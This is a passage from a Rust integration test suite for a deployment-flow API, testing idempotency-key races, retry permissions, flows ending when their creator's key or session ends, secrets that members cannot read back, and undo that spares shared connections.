            json!({ "project": slug, "environment": "production", "kind": "app", "name": "race",
                    "spec": { "image": "ghcr.io/acme/web:1" }, "request_key": "b2-rr" }),
        ),
        (
            "p_sources.connections",
            "/v1/sources/connections",
            json!({ "host": "fake", "kind": "none", "label": "race", "request_key": "b2-rc" }),
        ),
    ] {
        let ((s1, one), (s2, two), back) = race(pool, table, clients, path, &body).await;
        clients = back;
        assert_eq!(
            id_of(s1, &one),
            id_of(s2, &two),
            "{path}: one key at once makes one object"
        );
    }
}

/// Only the account that created a flow retries it (Bob, an admin who may create flows, is refused,
/// and the flow is not taken over); the creator's retry is the control.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn only_the_creator_retries_a_failed_flow() {
    let Some(app) = app().await else { return };
    let (mut alice, _) = owner(&app, "dfl-s3").await;
    let target = target_of(&mut alice, "dfl-s3").await;
    let mut bob = super::join(&app, &mut alice, &unique("dfl-s3-bob"), "admin").await;
    let express = load("express-api", Visibility::Public);
    let project = project_name("dfl-s3");
    let unplaced = plan(
        &mut alice,
        json!({ "repository": express, "project": project }),
    )
    .await;
    let flow = unplaced["flow"].as_str().unwrap().to_owned();
    let (status, _) = create(
        &mut alice,
        json!({ "flow": flow, "project": project, "plan_hash": unplaced["plan_hash"] }),
        None,
    )
    .await;
    assert_eq!(status, StatusCode::ACCEPTED);
    let failed = settle_flow(&app, &mut alice, &flow).await;
    assert_eq!(failed["status"], "failed", "{failed}");
    let (status, refused) = create(&mut bob, json!({ "flow": flow }), None).await;
    assert_eq!(
        status,
        StatusCode::FORBIDDEN,
        "another account's retry: {refused}"
    );
    let resource = step_of(&failed, "create_resource")["object"]
        .as_str()
        .unwrap()
        .to_owned();
    let (status, moved) = alice
        .call(
            Method::POST,
            &format!("/v1/resources/{resource}/move"),
            Some(json!({ "placement": { "target": target } })),
        )
        .await;
    assert!(status.is_success(), "{moved}");
    let (status, retried) = create(&mut alice, json!({ "flow": flow }), None).await;
    assert_eq!(status, StatusCode::ACCEPTED, "the control: {retried}");
    let ended = settle_flow(&app, &mut alice, &flow).await;
    assert_eq!(ended["status"], "succeeded", "{ended}");
}

/// (a) two creates with one key at once (queued on the flow's row) both answer the one flow; (b) a
/// retry with its own key leaves the create's key answering, so the client that lost the create's
/// answer replays it after the retry.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn one_idempotency_key_answers_its_flow_through_races_and_retries() {
    let Some(app) = app().await else { return };
    let pool = app.inspect();
    let (mut alice, _) = owner(&app, "dfl-s4").await;
    let target = target_of(&mut alice, "dfl-s4").await;
    let (robot, _) = key_client(&app, &mut alice, &[]).await;
    let express = load("express-api", Visibility::Public);
    // (a)
    let project = project_name("dfl-s4a");
    let planned = plan(
        &mut alice,
        json!({ "repository": express, "target": target, "project": project }),
    )
    .await;
    let flow = planned["flow"].as_str().unwrap().to_owned();
    let body = json!({ "flow": flow, "project": project, "plan_hash": planned["plan_hash"] });
    let (mut lock, pid) = holder(pool).await;
    sqlx::query("SELECT id FROM p_deploy_flow.flows WHERE id = $1 FOR UPDATE")
        .bind(&flow)
        .execute(&mut *lock)
        .await
        .unwrap();
    let (a, b) = (body.clone(), body.clone());
    let one = tokio::spawn(async move {
        let answer = create(&mut alice, a, Some("s4-race")).await;
        (alice, answer)
    });
    let mut robot = robot;
    let two = tokio::spawn(async move {
        let answer = create(&mut robot, b, Some("s4-race")).await;
        (robot, answer)
    });
    until_blocked(pool, pid, 2).await;
    lock.commit().await.unwrap();
    let (mut alice, (s1, first)) = one.await.unwrap();
    let (_, (s2, second)) = two.await.unwrap();
    assert_eq!(s1, StatusCode::ACCEPTED, "{first}");
    assert_eq!(s2, StatusCode::ACCEPTED, "the second replays: {second}");
    assert_eq!(first["flow"], second["flow"]);
    // (b)
    let project = project_name("dfl-s4b");
    let unplaced = plan(
        &mut alice,
        json!({ "repository": express, "project": project }),
    )
    .await;
    let flow = unplaced["flow"].as_str().unwrap().to_owned();
    let original = json!({ "flow": flow, "project": project, "plan_hash": unplaced["plan_hash"] });
    let (status, _) = create(&mut alice, original.clone(), Some("s4-create")).await;
    assert_eq!(status, StatusCode::ACCEPTED);
    let failed = settle_flow(&app, &mut alice, &flow).await;
    assert_eq!(failed["status"], "failed", "{failed}");
    let resource = step_of(&failed, "create_resource")["object"]
        .as_str()
        .unwrap()
        .to_owned();
    let (status, moved) = alice
        .call(
            Method::POST,
            &format!("/v1/resources/{resource}/move"),
            Some(json!({ "placement": { "target": target } })),
        )
        .await;
    assert!(status.is_success(), "{moved}");
    let (status, retried) = create(&mut alice, json!({ "flow": flow }), Some("s4-retry")).await;
    assert_eq!(status, StatusCode::ACCEPTED, "{retried}");
    let (status, replayed) = create(&mut alice, original, Some("s4-create")).await;
    assert_eq!(
        status,
        StatusCode::ACCEPTED,
        "the create's key still answers: {replayed}"
    );
    assert_eq!(replayed["flow"], flow.as_str());
    let (status, again) = create(&mut alice, json!({ "flow": flow }), Some("s4-retry")).await;
    assert_eq!(
        status,
        StatusCode::ACCEPTED,
        "the retry's key answers too: {again}"
    );
    let ended = settle_flow(&app, &mut alice, &flow).await;
    assert_eq!(ended["status"], "succeeded", "{ended}");
}

/// A member (no `sources:manage`) deploys a public repository from a host with no connection yet,
/// and two flows planned before either ran end with one public connection between them. The
/// control: the member still cannot make a credentialed connection.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_member_deploys_a_public_repository_and_two_flows_share_one_connection() {
    let Some(app) = app().await else { return };
    let (mut alice, _) = owner(&app, "dfl-p1").await;
    let target = target_of(&mut alice, "dfl-p1").await;
    let mut bob = super::join(&app, &mut alice, &unique("dfl-p1-bob"), "member").await;
    let express = load("express-api", Visibility::Public);
    let mut flows = Vec::new();
    for client in [&mut bob, &mut alice] {
        let project = project_name("dfl-p1");
        let planned = plan(
            client,
            json!({ "repository": express, "target": target, "project": project }),
        )
        .await;
        assert_eq!(planned["operations"][0]["op"], "ensure_connection");
        assert!(
            !codes(&planned["findings"]).contains(&"permission.missing".to_owned()),
            "{planned}"
        );
        assert_eq!(planned["blocked"], false, "{planned}");
        flows.push((
            planned["flow"].as_str().unwrap().to_owned(),
            project,
            planned["plan_hash"].clone(),
        ));
    }
    for (i, (flow, project, hash)) in flows.iter().enumerate() {
        let client = if i == 0 { &mut bob } else { &mut alice };
        let (status, started) = create(
            client,
            json!({ "flow": flow, "project": project, "plan_hash": hash }),
            None,
        )
        .await;
        assert_eq!(status, StatusCode::ACCEPTED, "{started}");
    }
    let mut connections = Vec::new();
    for (i, (flow, _, _)) in flows.iter().enumerate() {
        let client = if i == 0 { &mut bob } else { &mut alice };
        let ended = settle_flow(&app, client, flow).await;
        assert_eq!(ended["status"], "succeeded", "{ended}");
        connections.push(step_of(&ended, "ensure_connection")["object"].clone());
    }
    let (_, listed) = alice
        .call(Method::GET, "/v1/sources/connections", None)
        .await;
    let public: Vec<&Value> = listed
        .as_array()
        .unwrap()
        .iter()
        .filter(|c| c["host"] == "fake" && c["kind"] == "none")
        .collect();
    assert_eq!(public.len(), 1, "one public connection: {listed}");
    assert_eq!(connections[0], public[0]["id"]);
    assert_eq!(connections[1], public[0]["id"]);
    let (status, refused) = bob
        .call(
            Method::POST,
            "/v1/sources/connections",
            Some(json!({ "host": "fake", "kind": "token", "token": "t0ken" })),
        )
        .await;
    assert_eq!(status, StatusCode::FORBIDDEN, "the control: {refused}");
}

/// Plans and creates `repository` on `target` as project `project`; the flow.
async fn start_flow(client: &mut Client, repository: &str, target: &str, project: &str) -> String {
    let planned = plan(
        client,
        json!({ "repository": repository, "target": target, "project": project }),
    )
    .await;
    let flow = planned["flow"].as_str().unwrap().to_owned();
    let (status, started) = create(
        client,
        json!({ "flow": flow, "project": project, "plan_hash": planned["plan_hash"] }),
        None,
    )
    .await;
    assert_eq!(status, StatusCode::ACCEPTED, "{started}");
    flow
}

/// A flow acts as a bounded principal (the creator's permissions at create, a run that no person is
/// present for), and stops when the key or the session that created it ends, or the account is
/// deleted: the next step is refused, the flow fails and what it made is taken back. The control: a
/// flow whose session stays live runs to its end.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_flow_stops_when_the_key_or_session_that_created_it_ends() {
    let Some(app) = app().await else { return };
    let pool = app.inspect();
    let (mut alice, ws) = owner(&app, "dfl-p2").await;
    let target = target_of(&mut alice, "dfl-p2").await;
    let express = load("express-api", Visibility::Public);
    // A key, revoked before the first step.
    let (mut robot, key) = key_client(&app, &mut alice, &[]).await;
    let keyed = project_name("dfl-p2k");
    let by_key = start_flow(&mut robot, &express, &target, &keyed).await;
    let (_, principal, credential, _) = flow_row(pool, &by_key).await;
    assert_eq!(principal["kind"], "workflow", "{principal}");
    assert_eq!(
        credential.as_ref().map(|c| c["kind"].clone()),
        Some(json!("api_key")),
        "{credential:?}"
    );
    let (status, _) = alice
        .call(Method::DELETE, &format!("/v1/account/api-keys/{key}"), None)
        .await;
    assert!(status.is_success(), "{status}");
    // A session, signed out.
    let mut dana = super::join(&app, &mut alice, &unique("dfl-p2-dana"), "admin").await;
    let signed = project_name("dfl-p2s");
    let by_session = start_flow(&mut dana, &express, &target, &signed).await;
    let (status, _) = dana.call(Method::POST, "/v1/auth/sign-out", None).await;
    assert!(status.is_success(), "{status}");
    // An account, deleted.
    let mut erin = super::join(&app, &mut alice, &unique("dfl-p2-erin"), "admin").await;
    let deleted = project_name("dfl-p2d");
    let by_deleted = start_flow(&mut erin, &express, &target, &deleted).await;
    let (status, gone) = erin.call(Method::DELETE, "/v1/account", None).await;
    assert_eq!(status, StatusCode::NO_CONTENT, "{gone}");
    for (flow, project, case) in [
        (&by_key, &keyed, "a revoked key"),
        (&by_session, &signed, "an ended session"),
        (&by_deleted, &deleted, "a deleted account"),
    ] {
        let (status, steps) = drive(&app, flow).await;
        assert_eq!(status, "failed", "{case}: {steps:?}");
        assert!(
            steps.iter().any(|s| s["state"] == "failed"),
            "{case}: a step was refused: {steps:?}"
        );
        assert_eq!(
            live_projects(pool, ws, project).await,
            0,
            "{case}: what it made was taken back: {steps:?}"
        );
    }
    // The control: Alice's session stays live.
    let live = project_name("dfl-p2c");
    let by_alice = start_flow(&mut alice, &express, &target, &live).await;
    let ended = settle_flow(&app, &mut alice, &by_alice).await;
    assert_eq!(ended["status"], "succeeded", "{ended}");
}

/// End to end, the given value waited past its 24 hours (the prune took it), so `variables` fails
/// after `DATABASE_URL` was set and `undo` takes the app and its database back; the retry asks for
/// the value again and sets both on the new app.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_retry_after_undo_sets_the_secret_and_the_database_url_on_the_new_app() {
    let Some(app) = app().await else { return };
    let pool = app.inspect();
    let (mut alice, ws) = owner(&app, "dfl-b3").await;
    let target = target_of(&mut alice, "dfl-b3").await;
    let express = load("express-api", Visibility::Public);
    let project = project_name("dfl-b3");
    let choices = json!({ "project": project,
                          "variables": { "DATABASE_URL": "reference", "SECRET": "given" } });
    let mut body = json!({ "repository": express, "target": target });
    body.as_object_mut()
        .unwrap()
        .extend(choices.as_object().unwrap().clone());
    let planned = plan(&mut alice, body).await;
    assert_eq!(planned["blocked"], false, "{planned}");
    let flow = planned["flow"].as_str().unwrap().to_owned();
    let mut create_body = choices.clone();
    create_body["flow"] = json!(flow);
    create_body["plan_hash"] = planned["plan_hash"].clone();
    create_body["values"] = json!({ "SECRET": "first-value" });
    let (status, started) = create(&mut alice, create_body, None).await;
    assert_eq!(status, StatusCode::ACCEPTED, "{started}");
    sqlx::query("DELETE FROM p_deploy_flow.pending_values WHERE flow_id = $1")
        .bind(&flow)
        .execute(pool)
        .await
        .unwrap();
    let failed = settle_flow(&app, &mut alice, &flow).await;
    assert_eq!(failed["status"], "failed", "{failed}");
    let first_app = step_of(&failed, "create_resource")["object"]
        .as_str()
        .unwrap()
        .to_owned();
    assert_eq!(
        step_of(&failed, "create_resource")["state"],
        "undone",
        "{failed}"
    );
    let (status, refused) = create(&mut alice, json!({ "flow": flow }), None).await;
    assert_eq!(
        status,
        StatusCode::BAD_REQUEST,
        "the retry asks for the value again: {refused}"
    );
    let (status, retried) = create(
        &mut alice,
        json!({ "flow": flow, "values": { "SECRET": "second-value" } }),
        None,
    )
    .await;
    assert_eq!(status, StatusCode::ACCEPTED, "{retried}");
    let ended = settle_flow(&app, &mut alice, &flow).await;
    // The retry reaches its deploy with every variable set. This installation provisions no
    // database, so the deployment itself may stop at the unresolved database address: that ends
    // the flow at `deploy` (nothing is taken back), which is not the claim here.
    assert!(
        ended["status"] == "succeeded"
            || (ended["status"] == "failed" && ended["diagnosis"]["step"] == "deploy"),
        "{ended}"
    );
    for name in ["DATABASE_URL", "SECRET"] {
        let set = ended["steps"]
            .as_array()
            .unwrap()
            .iter()
            .find(|s| s["op"] == "set_variable" && s["subject"] == name)
            .unwrap_or_else(|| panic!("no step sets {name}: {ended}"));
        assert_eq!(set["state"], "done", "{name}: {ended}");
    }
    assert_eq!(step_of(&ended, "deploy")["state"], "done", "{ended}");
    let new_app = step_of(&ended, "create_resource")["object"]
        .as_str()
        .unwrap()
        .to_owned();
    assert_ne!(new_app, first_app, "the retry made a new app");
    let mut variables: Vec<String> = sqlx::query_scalar(
        "SELECT name FROM p_secrets.variables WHERE workspace_id = $1 AND resource_id = $2",
    )
    .bind(ws.to_string())
    .bind(&new_app)
    .fetch_all(pool)
    .await
    .unwrap();
    variables.sort();
    assert_eq!(variables, ["DATABASE_URL", "SECRET"], "{ended}");
    // Spec 035: the flow's database is made through `databases.create`, so its stored spec names
    // the major and flavour the catalogue gave it.
    let database = step_of(&ended, "create_database")["object"]
        .as_str()
        .unwrap()
        .to_owned();
    let spec: Value = sqlx::query_scalar("SELECT spec FROM p_resources.resources WHERE id = $1")
        .bind(&database)
        .fetch_one(pool)
        .await
        .unwrap();
    assert_eq!(spec["engine"], "postgres", "{spec}");
    assert_eq!(spec["version"], "18", "{spec}");
    assert_eq!(spec["flavour"], "standard", "{spec}");
}

/// A flow whose program ended without finishing it (its compensation failed, or the program is
/// gone) is settled `failed` by the daily prune, saying why; a flow still applying within the hours
/// a program may run is left alone (the control).
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_flow_its_program_left_applying_is_settled_failed() {
    let Some(app) = app().await else { return };
    let pool = app.inspect();
    let (mut alice, _) = owner(&app, "dfl-s2").await;
    let express = load("express-api", Visibility::Public);
    let mut flows = Vec::new();
    for hours in [4, 1] {
        let (_, out) = detect(&mut alice, json!({ "repository": express })).await;
        let flow = out["flow"].as_str().unwrap().to_owned();
        sqlx::query(
            "UPDATE p_deploy_flow.flows SET status = 'applying', program_id = 'prg_01J0000000000000000000GONE',
                    updated_at = now() - make_interval(hours => $2) WHERE id = $1",
        )
        .bind(&flow)
        .bind(hours)
        .execute(pool)
        .await
        .unwrap();
        flows.push(flow);
    }
    super::run_job(&app, "deploy-flow.prune").await;
    let (status, got) = alice
        .call(
            Method::GET,
            &format!("/v1/deploy-flow/flows/{}", flows[0]),
            None,
        )
        .await;
    assert_eq!(status, StatusCode::OK, "{got}");
    assert_eq!(got["status"], "failed", "{got}");
    assert!(
        got["diagnosis"]["cause"]
            .as_str()
            .is_some_and(|c| c.contains("program")),
        "{got}"
    );
    let (state, _, _, _) = flow_row(pool, &flows[1]).await;
    assert_eq!(
        state, "applying",
        "the control: an hour is within a program's time"
    );
}

/// A key scoped without the plan's permissions plans `permission.missing` and creates nothing; an
/// admin who loses the role after pressing create makes nothing either (each step checks the role
/// as it is now, within what was held at create).
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_narrow_key_or_a_lost_role_creates_nothing() {
    let Some(app) = app().await else { return };
    let pool = app.inspect();
    let (mut alice, ws) = owner(&app, "dfl-s6").await;
    let target = target_of(&mut alice, "dfl-s6").await;
    let express = load("express-api", Visibility::Public);
    let (mut narrow, _) = key_client(
        &app,
        &mut alice,
        &["deploy-flow:read", "deploy-flow:create"],
    )
    .await;
    let project = project_name("dfl-s6k");
    let planned = plan(
        &mut narrow,
        json!({ "repository": express, "target": target, "project": project }),
    )
    .await;
    assert!(
        codes(&planned["findings"]).contains(&"permission.missing".to_owned()),
        "{planned}"
    );
    let (status, refused) = create(
        &mut narrow,
        json!({ "flow": planned["flow"], "project": project, "plan_hash": planned["plan_hash"] }),
        None,
    )
    .await;
    assert_eq!(status, StatusCode::UNPROCESSABLE_ENTITY, "{refused}");
    assert_eq!(live_projects(pool, ws, &project).await, 0);
    let mut bob = super::join(&app, &mut alice, &unique("dfl-s6-bob"), "admin").await;
    let (_, me) = bob.call(Method::GET, "/v1/auth/me", None).await;
    let bob_id = me["account"]["id"].as_str().unwrap().to_owned();
    let project = project_name("dfl-s6r");
    let planned = plan(
        &mut bob,
        json!({ "repository": express, "target": target, "project": project }),
    )
    .await;
    let flow = planned["flow"].as_str().unwrap().to_owned();
    let (status, started) = create(
        &mut bob,
        json!({ "flow": flow, "project": project, "plan_hash": planned["plan_hash"] }),
        None,
    )
    .await;
    assert_eq!(status, StatusCode::ACCEPTED, "{started}");
    let (status, body) = alice
        .call(
            Method::PUT,
            &format!("/v1/teams/{ws}/members/{bob_id}"),
            Some(json!({ "role": "viewer" })),
        )
        .await;
    assert_eq!(status, StatusCode::NO_CONTENT, "{body}");
    let (status, steps) = drive(&app, &flow).await;
    assert_eq!(status, "failed", "{steps:?}");
    assert_eq!(live_projects(pool, ws, &project).await, 0, "{steps:?}");
}

// ── Secrets, sessions and what a flow holds ─────────────────────────────────

/// The variables of `resource` as `client` lists them, by name.
async fn variables_of(
    client: &mut Client,
    resource: &str,
) -> std::collections::BTreeMap<String, Value> {
    let (status, listed) = client
        .call(
            Method::GET,
            &format!("/v1/secrets/resources/{resource}/variables"),
            None,
        )
        .await;
    assert_eq!(status, StatusCode::OK, "{listed}");
    listed
        .as_array()
        .unwrap()
        .iter()
        .map(|v| (v["name"].as_str().unwrap().to_owned(), v.clone()))
        .collect()
}

/// A value given at create is set as a secret. Neither its creator nor another member (both hold
/// `secrets:read`) reads it back through `variables.list` or `variables.get`; a generated value is
/// not read back either (secret by kind, H09). The control: the planned reference `DATABASE_URL` is
/// not a secret and reads back as the plan wrote it.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_given_value_is_a_secret_no_member_reads_back() {
    let Some(app) = app().await else { return };
    let (mut alice, _) = owner(&app, "dfl-n1").await;
    let target = target_of(&mut alice, "dfl-n1").await;
    let mut bob = super::join(&app, &mut alice, &unique("dfl-n1-bob"), "member").await;
    let express = load("express-api", Visibility::Public);
    let project = project_name("dfl-n1");
    let given = format!("n1-given-{}", ulid::Ulid::new());
    let choices = json!({ "project": project, "variables": {
        "DATABASE_URL": "reference", "PAYMENT_API_KEY": "given", "SESSION_KEY": "generated" } });
    let mut body = json!({ "repository": express, "target": target });
    body.as_object_mut()
        .unwrap()
        .extend(choices.as_object().unwrap().clone());
    let planned = plan(&mut alice, body).await;
    assert_eq!(planned["blocked"], false, "{planned}");
    let flow = planned["flow"].as_str().unwrap().to_owned();
    let mut create_body = choices.clone();
    create_body["flow"] = json!(flow);
    create_body["plan_hash"] = planned["plan_hash"].clone();
    create_body["values"] = json!({ "PAYMENT_API_KEY": given });
    let (status, started) = create(&mut alice, create_body, None).await;
    assert_eq!(status, StatusCode::ACCEPTED, "{started}");
    let ended = settle_flow(&app, &mut alice, &flow).await;
    // As in `a_retry_after_undo_sets_the_secret_and_the_database_url_on_the_new_app`: every
    // variable is set before the deploy; the deployment itself may stop at the database address
    // this installation does not provision, which is not the claim here.
    for name in ["DATABASE_URL", "PAYMENT_API_KEY", "SESSION_KEY"] {
        let set = ended["steps"]
            .as_array()
            .unwrap()
            .iter()
            .find(|s| s["op"] == "set_variable" && s["subject"] == name)
            .unwrap_or_else(|| panic!("no step sets {name}: {ended}"));
        assert_eq!(set["state"], "done", "{name}: {ended}");
    }
    let resource = step_of(&ended, "create_resource")["object"]
        .as_str()
        .unwrap()
        .to_owned();
    for (who, client) in [("the creator", &mut alice), ("another member", &mut bob)] {
        let listed = variables_of(client, &resource).await;
        let text = serde_json::to_string(&listed).unwrap();
        assert!(
            !text.contains(&given),
            "{who} lists the given value: {text}"
        );
        assert_eq!(listed["PAYMENT_API_KEY"]["kind"], "secret", "{who}: {text}");
        for name in ["PAYMENT_API_KEY", "SESSION_KEY"] {
            let id = listed[name]["id"].as_str().unwrap();
            let (status, got) = client
                .call(Method::GET, &format!("/v1/secrets/variables/{id}"), None)
                .await;
            assert_eq!(status, StatusCode::OK, "{who}: {got}");
            assert_eq!(got["secret"], true, "{who}: {name}: {got}");
            assert!(got["value"].is_null(), "{who} reads {name} back: {got}");
        }
        // The control.
        let id = listed["DATABASE_URL"]["id"].as_str().unwrap();
        let (status, got) = client
            .call(Method::GET, &format!("/v1/secrets/variables/{id}"), None)
            .await;
        assert_eq!(status, StatusCode::OK, "{who}: {got}");
        assert!(
            got["value"].as_str().is_some_and(|v| v.contains("${{")),
            "{who}: the control reads back: {got}"
        );
    }
}

/// The account id of a client signed in with a session.
async fn account_id(client: &mut Client) -> String {
    let (_, me) = client.call(Method::GET, "/v1/auth/me", None).await;
    me["account"]["id"]
        .as_str()
        .unwrap_or_else(|| panic!("no account: {me}"))
        .to_owned()
}

/// The seq of a plan's first operation `op`.
fn seq_of(planned: &Value, op: &str) -> i64 {
    planned["operations"]
        .as_array()
        .unwrap()
        .iter()
        .find(|o| o["op"] == op)
        .and_then(|o| o["seq"].as_i64())
        .unwrap_or_else(|| panic!("no {op}: {planned}"))
}

/// A request key is its caller's own. Bob, a member who may create projects and resources, claims
/// the keys Alice's flow will use next (its id and run are visible to him) with bodies of his own,
/// before she presses create: her flow makes its own objects and runs to its end. The control:
/// Alice herself, with one of those keys and another body, still gets the coded 409.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn another_member_claiming_a_flows_keys_does_not_touch_it() {
    let Some(app) = app().await else { return };
    let (mut alice, _) = owner(&app, "dfl-n4").await;
    let target = target_of(&mut alice, "dfl-n4").await;
    let mut bob = super::join(&app, &mut alice, &unique("dfl-n4-bob"), "member").await;
    let express = load("express-api", Visibility::Public);
    let project = project_name("dfl-n4");
    let planned = plan(
        &mut alice,
        json!({ "repository": express, "target": target, "project": project }),
    )
    .await;
    let flow = planned["flow"].as_str().unwrap().to_owned();
    let key = |op: &str| format!("{flow}:1:{}", seq_of(&planned, op));
    let squat = project_name("dfl-n4-bob");
    let (status, theirs) = bob
        .call(
            Method::POST,
            "/v1/projects",
            Some(json!({ "name": squat, "kind": "app", "request_key": key("create_project") })),
        )
        .await;
    assert!(status.is_success(), "{theirs}");
    let (status, their_app) = bob
        .call(
            Method::POST,
            "/v1/resources",
            Some(
                json!({ "project": squat, "environment": "production", "kind": "app",
                         "name": "web", "spec": { "image": "ghcr.io/acme/web:1" },
                         "request_key": key("create_resource") }),
            ),
        )
        .await;
    assert!(status.is_success(), "{their_app}");
    let (status, started) = create(
        &mut alice,
        json!({ "flow": flow, "project": project, "plan_hash": planned["plan_hash"] }),
        None,
    )
    .await;
    assert_eq!(status, StatusCode::ACCEPTED, "{started}");
    let ended = settle_flow(&app, &mut alice, &flow).await;
    assert_eq!(ended["status"], "succeeded", "{ended}");
    assert_eq!(ended["result"]["project"], project.as_str(), "{ended}");
    assert_ne!(
        step_of(&ended, "create_resource")["object"],
        their_app["id"],
        "{ended}"
    );
    // The control.
    let (status, mismatch) = alice
        .call(
            Method::POST,
            "/v1/projects",
            Some(json!({ "name": format!("{project}-x"), "kind": "app",
                         "request_key": key("create_project") })),
        )
        .await;
    assert_eq!(status, StatusCode::CONFLICT, "{mismatch}");
    assert!(
        mismatch.to_string().contains("request-key-mismatch"),
        "{mismatch}"
    );
}

/// Holds `key` of `caller` in `table` (a plugin's `request_keys`) uncommitted: a call that claims
/// the same key waits on this row until the holder ends, and a rollback lets it through as if
/// nothing had been there. The holder's backend pid, for [`until_blocked`].
async fn stall_key(
    pool: &sqlx::PgPool,
    table: &str,
    ws: WorkspaceId,
    caller: &str,
    key: &str,
) -> (sqlx::Transaction<'static, sqlx::Postgres>, i32) {
    let (mut tx, pid) = holder(pool).await;
    sqlx::query(sqlx::AssertSqlSafe(format!(
        "INSERT INTO {table} (workspace_id, key, object_id, caller, fingerprint)
         VALUES ($1, $2, '', $3, 'held by the test')"
    )))
    .bind(ws.to_string())
    .bind(key)
    .bind(caller)
    .execute(&mut *tx)
    .await
    .unwrap();
    (tx, pid)
}

/// Runs `flow`'s program once in the background: until it ends, sleeps, or waits on a lock.
fn run_in_background(app: &App, flow: &str) -> tokio::task::JoinHandle<()> {
    let engine = app.jobs.programs.clone().expect("the program engine");
    let pool = app.inspect().clone();
    let flow = flow.to_owned();
    tokio::spawn(async move {
        let program: String =
            sqlx::query_scalar("SELECT program_id FROM p_deploy_flow.flows WHERE id = $1")
                .bind(&flow)
                .fetch_one(&pool)
                .await
                .unwrap();
        let id = ever_one_programs::ProgramId::parse(&program).unwrap();
        let _ = engine.run_program(&id).await;
    })
}

/// A step of `steps` (as [`drive`] answers them) by its operation.
fn step_in<'a>(steps: &'a [Value], op: &str) -> &'a Value {
    steps
        .iter()
        .find(|s| s["op"] == op)
        .unwrap_or_else(|| panic!("no step {op}: {steps:?}"))
}

/// (a) flow A makes the workspace's public connection, flow B reuses it, then A fails before its
/// deploy (a variable name the platform reserves): A's `undo` takes back its project and app (the
/// control) but never the public connection, which holds no credential, so B runs on it to its end.
/// (b) In another team, a flow that reused a public connection fails before its deploy and the
/// connection is removed by hand: the retry resolves the connection again (it makes a new public
/// one) and runs to its end.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn one_flows_undo_never_breaks_a_flow_that_reused_its_connection() {
    let Some(app) = app().await else { return };
    let pool = app.inspect();
    let (mut alice, ws) = owner(&app, "dfl-n2").await;
    let target = target_of(&mut alice, "dfl-n2").await;
    let caller = account_id(&mut alice).await;
    let express = load("express-api", Visibility::Public);
    // (a) Both are planned before the workspace has a public connection: each plans to make it.
    let (a_project, b_project) = (project_name("dfl-n2a"), project_name("dfl-n2b"));
    let a_choices = json!({ "project": a_project, "variables": { "ONE_RESERVED": "generated" } });
    let mut a_body = json!({ "repository": express, "target": target });
    a_body
        .as_object_mut()
        .unwrap()
        .extend(a_choices.as_object().unwrap().clone());
    let a = plan(&mut alice, a_body).await;
    let b = plan(
        &mut alice,
        json!({ "repository": express, "target": target, "project": b_project }),
    )
    .await;
    for p in [&a, &b] {
        assert_eq!(p["operations"][0]["op"], "ensure_connection", "{p}");
        assert_eq!(p["blocked"], false, "{p}");
    }
    let a_flow = a["flow"].as_str().unwrap().to_owned();
    let b_flow = b["flow"].as_str().unwrap().to_owned();
    let mut a_create = a_choices.clone();
    a_create["flow"] = json!(a_flow);
    a_create["plan_hash"] = a["plan_hash"].clone();
    let (status, started) = create(&mut alice, a_create, None).await;
    assert_eq!(status, StatusCode::ACCEPTED, "{started}");
    let (status, started) = create(
        &mut alice,
        json!({ "flow": b_flow, "project": b_project, "plan_hash": b["plan_hash"] }),
        None,
    )
    .await;
    assert_eq!(status, StatusCode::ACCEPTED, "{started}");
    // Each flow waits at its project's key once its connection step is done: A made the
    // connection, then B reused it.
    let keys = "p_projects.request_keys";
    let a_key = format!("{a_flow}:1:{}", seq_of(&a, "create_project"));
    let b_key = format!("{b_flow}:1:{}", seq_of(&b, "create_project"));
    let (a_hold, a_pid) = stall_key(pool, keys, ws, &caller, &a_key).await;
    let (b_hold, b_pid) = stall_key(pool, keys, ws, &caller, &b_key).await;
    let a_run = run_in_background(&app, &a_flow);
    until_blocked(pool, a_pid, 1).await;
    let b_run = run_in_background(&app, &b_flow);
    until_blocked(pool, b_pid, 1).await;
    // A goes on, fails at `variables` and undoes, while B still waits.
    a_hold.rollback().await.unwrap();
    a_run.await.unwrap();
    let (a_status, a_steps) = drive(&app, &a_flow).await;
    assert_eq!(a_status, "failed", "{a_steps:?}");
    let connection = step_in(&a_steps, "ensure_connection").clone();
    assert_eq!(connection["state"], "done", "A made it: {a_steps:?}");
    for op in ["create_project", "create_resource"] {
        assert_eq!(
            step_in(&a_steps, op)["state"],
            "undone",
            "the control: {a_steps:?}"
        );
    }
    assert_eq!(live_projects(pool, ws, &a_project).await, 0);
    // B goes on, on the connection A made.
    b_hold.rollback().await.unwrap();
    b_run.await.unwrap();
    let ended = settle_flow(&app, &mut alice, &b_flow).await;
    assert_eq!(ended["status"], "succeeded", "{ended}");
    assert_eq!(
        step_of(&ended, "ensure_connection")["state"],
        "reused",
        "{ended}"
    );
    assert_eq!(
        step_of(&ended, "ensure_connection")["object"],
        connection["object"]
    );
    // (b)
    let (mut erin, _) = owner(&app, "dfl-n2r").await;
    let target = target_of(&mut erin, "dfl-n2r").await;
    let (status, made) = erin
        .call(
            Method::POST,
            "/v1/sources/connections/public",
            Some(json!({ "host": "fake" })),
        )
        .await;
    assert!(status.is_success(), "{made}");
    let first = made["id"].as_str().unwrap().to_owned();
    let project = project_name("dfl-n2e");
    let choices = json!({ "project": project, "variables": { "SECRET": "given" } });
    let mut body = json!({ "repository": express, "target": target });
    body.as_object_mut()
        .unwrap()
        .extend(choices.as_object().unwrap().clone());
    let planned = plan(&mut erin, body).await;
    assert_eq!(planned["operations"][0]["reuse"], true, "{planned}");
    let flow = planned["flow"].as_str().unwrap().to_owned();
    let mut create_body = choices.clone();
    create_body["flow"] = json!(flow);
    create_body["plan_hash"] = planned["plan_hash"].clone();
    create_body["values"] = json!({ "SECRET": "n2-value" });
    let (status, started) = create(&mut erin, create_body, None).await;
    assert_eq!(status, StatusCode::ACCEPTED, "{started}");
    // The given value waited past its time (the prune took it): `variables` fails, `undo` runs.
